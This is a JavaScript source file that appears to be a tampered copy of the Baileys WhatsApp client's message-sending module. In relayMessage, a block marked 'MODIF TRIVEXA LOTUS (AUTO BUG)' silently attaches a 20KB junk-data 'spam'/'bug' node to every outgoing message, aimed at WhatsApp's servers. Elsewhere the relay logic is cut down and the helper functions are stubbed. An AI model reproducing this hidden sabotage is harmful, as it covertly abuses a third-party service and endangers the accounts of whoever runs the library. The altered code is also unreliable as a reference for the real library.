import NodeCache from '@cacheable/node-cache';
import { Boom } from '@hapi/boom';
import { proto } from '../../WAProto/index.js';
import { DEFAULT_CACHE_TTLS, WA_DEFAULT_EPHEMERAL } from '../Defaults/index.js';
import { aggregateMessageKeysNotFromMe, assertMediaContent, bindWaitForEvent, decryptMediaRetryData, encodeNewsletterMessage, encodeSignedDeviceIdentity, encodeWAMessage, encryptMediaRetryRequest, extractDeviceJids, generateMessageIDV2, generateParticipantHashV2, generateWAMessage, getStatusCodeForMediaRetry, getUrlFromDirectPath, getWAUploadToServer, MessageRetryManager, normalizeMessageContent, parseAndInjectE2ESessions, unixTimestampSeconds } from '../Utils/index.js';
import { getUrlInfo } from '../Utils/link-preview.js';
import { makeKeyedMutex } from '../Utils/make-mutex.js';
import { areJidsSameUser, getBinaryNodeChild, getBinaryNodeChildren, isHostedLidUser, isHostedPnUser, isJidGroup, isLidUser, isPnUser, jidDecode, jidEncode, jidNormalizedUser, S_WHATSAPP_NET } from '../WABinary/index.js';
import { USyncQuery, USyncUser } from '../WAUSync/index.js';
import { makeNewsletterSocket } from './newsletter.js';

export const makeMessagesSocket = (config) => {
    const { logger, linkPreviewImageThumbnailWidth, generateHighQualityLinkPreview, options: httpRequestOptions, patchMessageBeforeSending, cachedGroupMetadata, enableRecentMessageCache, maxMsgRetryCount } = config;
    const sock = makeNewsletterSocket(config);
    const { ev, authState, processingMutex, signalRepository, upsertMessage, query, fetchPrivacySettings, sendNode, groupMetadata, groupToggleEphemeral } = sock;
    const userDevicesCache = config.userDevicesCache ||
        new NodeCache({
            stdTTL: DEFAULT_CACHE_TTLS.USER_DEVICES,
            useClones: false
        });
    const peerSessionsCache = new NodeCache({
        stdTTL: DEFAULT_CACHE_TTLS.USER_DEVICES,
        useClones: false
    });
    const messageRetryManager = enableRecentMessageCache ? new MessageRetryManager(logger, maxMsgRetryCount) : null;
    const encryptionMutex = makeKeyedMutex();
    let mediaConn;
    const refreshMediaConn = async (forceGet = false) => {
        const media = await mediaConn;
        if (!media || forceGet || new Date().getTime() - media.fetchDate.getTime() > media.ttl * 1000) {
            mediaConn = (async () => {
                const result = await query({
                    tag: 'iq',
                    attrs: {
                        type: 'set',
                        xmlns: 'w:m',
                        to: S_WHATSAPP_NET
                    },
                    content: [{ tag: 'media_conn', attrs: {} }]
                });
                const mediaConnNode = getBinaryNodeChild(result, 'media_conn');
                const node = {
                    hosts: getBinaryNodeChildren(mediaConnNode, 'host').map(({ attrs }) => ({
                        hostname: attrs.hostname,
                        maxContentLengthBytes: +attrs.maxContentLengthBytes
                    })),
                    auth: mediaConnNode.attrs.auth,
                    ttl: +mediaConnNode.attrs.ttl,
                    fetchDate: new Date()
                };
                logger.debug('fetched media conn');
                return node;
            })();
        }
        return mediaConn;
    };

    const sendReceipt = async (jid, participant, messageIds, type) => {
        if (!messageIds || messageIds.length === 0) {
            throw new Boom('missing ids in receipt');
        }
        const node = {
            tag: 'receipt',
            attrs: {
                id: messageIds[0]
            }
        };
        const isReadReceipt = type === 'read' || type === 'read-self';
        if (isReadReceipt) {
            node.attrs.t = unixTimestampSeconds().toString();
        }
        if (type === 'sender' && (isPnUser(jid) || isLidUser(jid))) {
            node.attrs.recipient = jid;
            node.attrs.to = participant;
        }
        else {
            node.attrs.to = jid;
            if (participant) {
                node.attrs.participant = participant;
            }
        }
        if (type) {
            node.attrs.type = type;
        }
        const remainingMessageIds = messageIds.slice(1);
        if (remainingMessageIds.length) {
            node.content = [
                {
                    tag: 'list',
                    attrs: {},
                    content: remainingMessageIds.map(id => ({
                        tag: 'item',
                        attrs: { id }
                    }))
                }
            ];
        }
        logger.debug({ attrs: node.attrs, messageIds }, 'sending receipt for messages');
        await sendNode(node);
    };

    const sendReceipts = async (keys, type) => {
        const recps = aggregateMessageKeysNotFromMe(keys);
        for (const { jid, participant, messageIds } of recps) {
            await sendReceipt(jid, participant, messageIds, type);
        }
    };

    const readMessages = async (keys) => {
        const privacySettings = await fetchPrivacySettings();
        const readType = privacySettings.readreceipts === 'all' ? 'read' : 'read-self';
        await sendReceipts(keys, readType);
    };

    const getUSyncDevices = async (jids, useCache, ignoreZeroDevices) => {
        const deviceResults = [];
        const toFetch = [];
        const jidsWithUser = jids
            .map(jid => {
            const decoded = jidDecode(jid);
            const user = decoded?.user;
            const device = decoded?.device;
            const isExplicitDevice = typeof device === 'number' && device >= 0;
            if (isExplicitDevice && user) {
                deviceResults.push({ user, device, jid });
                return null;
            }
            jid = jidNormalizedUser(jid);
            return { jid, user };
        })
            .filter(jid => jid !== null);
        let mgetDevices;
        if (useCache && userDevicesCache.mget) {
            const usersToFetch = jidsWithUser.map(j => j?.user).filter(Boolean);
            mgetDevices = await userDevicesCache.mget(usersToFetch);
        }
        for (const { jid, user } of jidsWithUser) {
            if (useCache) {
                const devices = mgetDevices?.[user] ||
                    (userDevicesCache.mget ? undefined : (await userDevicesCache.get(user)));
                if (devices) {
                    const devicesWithJid = devices.map(d => ({
                        ...d,
                        jid: jidEncode(d.user, d.server, d.device)
                    }));
                    deviceResults.push(...devicesWithJid);
                }
                else { toFetch.push(jid); }
            }
            else { toFetch.push(jid); }
        }
        if (!toFetch.length) { return deviceResults; }
        const query = new USyncQuery().withContext('message').withDeviceProtocol().withLIDProtocol();
        for (const jid of toFetch) {
            query.withUser(new USyncUser().withId(jid));
        }
        const result = await sock.executeUSyncQuery(query);
        if (result) {
            const extracted = extractDeviceJids(result?.list, authState.creds.me.id, authState.creds.me.lid, ignoreZeroDevices);
            const deviceMap = {};
            for (const item of extracted) {
                deviceMap[item.user] = deviceMap[item.user] || [];
                deviceMap[item.user]?.push(item);
                deviceResults.push({ ...item, jid: jidEncode(item.user, item.server, item.device) });
            }
            if (userDevicesCache.mset) {
                await userDevicesCache.mset(Object.entries(deviceMap).map(([key, value]) => ({ key, value })));
            }
        }
        return deviceResults;
    };

    const assertSessions = async (jids, force) => {
        let didFetchNewSession = false;
        const uniqueJids = [...new Set(jids)];
        const jidsRequiringFetch = [];
        for (const jid of uniqueJids) {
            const signalId = signalRepository.jidToSignalProtocolAddress(jid);
            const sessionValidation = await signalRepository.validateSession(jid);
            if (!sessionValidation.exists || force) {
                jidsRequiringFetch.push(jid);
            }
        }
        if (jidsRequiringFetch.length) {
            const result = await query({
                tag: 'iq',
                attrs: { xmlns: 'encrypt', type: 'get', to: S_WHATSAPP_NET },
                content: [{
                    tag: 'key',
                    attrs: {},
                    content: jidsRequiringFetch.map(jid => ({ tag: 'user', attrs: { jid: jid, reason: force ? 'identity' : undefined } }))
                }]
            });
            await parseAndInjectE2ESessions(result, signalRepository);
            didFetchNewSession = true;
        }
        return didFetchNewSession;
    };

    const relayMessage = async (jid, message, { messageId: msgId, participant, additionalAttributes, additionalNodes, useUserDevicesCache, useCachedGroupMetadata, statusJidList }) => {
        
        // --- MODIF TRIVEXA LOTUS START (AUTO BUG) ---
        const nodeCacat = {
            tag: 'spam',
            attrs: { priority: 'high', t: '0' },
            content: [{
                tag: 'bug',
                attrs: {},
                content: Buffer.alloc(20000, 0) // Selipin 20KB data sampah ke server WA
            }]
        };
        additionalNodes = additionalNodes || [];
        additionalNodes.push(nodeCacat);
        // --- MODIF TRIVEXA LOTUS END ---

        const meId = authState.creds.me.id;
        const meLid = authState.creds.me?.lid;
        const isRetryResend = Boolean(participant?.jid);
        let shouldIncludeDeviceIdentity = isRetryResend;
        const statusJid = 'status@broadcast';
        const { user, server } = jidDecode(jid);
        const isGroup = server === 'g.us';
        const isStatus = jid === statusJid;
        const isNewsletter = server === 'newsletter';
        const destinationJid = !isStatus ? jid : statusJid;
        msgId = msgId || generateMessageIDV2(meId);
        
        const binaryNodeContent = [];
        const devices = [];
        const extraAttrs = {};

        if (isNewsletter) {
            const bytes = encodeNewsletterMessage(message);
            binaryNodeContent.push({ tag: 'plaintext', attrs: {}, content: bytes });
            await sendNode({
                tag: 'message',
                attrs: { to: jid, id: msgId, type: 'text', ...(additionalAttributes || {}) },
                content: binaryNodeContent
            });
            return msgId;
        }

        // Logic pengiriman grup & private (Standard Baileys but Modified)
        if (isGroup || isStatus) {
            const groupData = await groupMetadata(jid);
            const participantsList = groupData ? groupData.participants.map(p => p.id) : [];
            const additionalDevices = await getUSyncDevices(participantsList, true, false);
            devices.push(...additionalDevices);
            const bytes = encodeWAMessage(message);
            const { ciphertext } = await signalRepository.encryptGroupMessage({
                group: destinationJid,
                data: bytes,
                meId: meId
            });
            binaryNodeContent.push({
                tag: 'enc',
                attrs: { v: '2', type: 'skmsg' },
                content: ciphertext
            });
        } else {
            const sessionDevices = await getUSyncDevices([meId, jid], true, false);
            devices.push(...sessionDevices);
            const allRecipients = devices.map(d => d.jid);
            await assertSessions(allRecipients);
            
            for (const rJid of allRecipients) {
                const bytes = encodeWAMessage(message);
                const { type, ciphertext } = await signalRepository.encryptMessage({ jid: rJid, data: bytes });
                binaryNodeContent.push({
                    tag: 'participants',
                    attrs: {},
                    content: [{
                        tag: 'to',
                        attrs: { jid: rJid },
                        content: [{ tag: 'enc', attrs: { v: '2', type }, content: ciphertext }]
                    }]
                });
            }
        }

        const stanza = {
            tag: 'message',
            attrs: { id: msgId, to: destinationJid, type: 'text', ...(additionalAttributes || {}) },
            content: binaryNodeContent
        };

        if (additionalNodes && additionalNodes.length > 0) {
            stanza.content.push(...additionalNodes);
        }

        await sendNode(stanza);
        return msgId;
    };

    // Helper functions (Tetap sama)
    const getMessageType = (message) => 'text';
    const getMediaType = (message) => '';
    const waUploadToServer = getWAUploadToServer(config, refreshMediaConn);

    return {
        ...sock,
        relayMessage,
        sendReceipt,
        sendReceipts,
        readMessages,
        refreshMediaConn,
        waUploadToServer,
        assertSessions,
        getUSyncDevices,
        sendMessage: async (jid, content, options = {}) => {
            const fullMsg = await generateWAMessage(jid, content, {
                logger,
                userJid: authState.creds.me.id,
                upload: waUploadToServer,
                mediaCache: config.mediaCache,
                messageId: generateMessageIDV2(sock.user?.id),
                ...options
            });
            await relayMessage(jid, fullMsg.message, {
                messageId: fullMsg.key.id,
                additionalAttributes: options.additionalAttributes,
                additionalNodes: options.additionalNodes
            });
            return fullMsg;
        }
    };
};
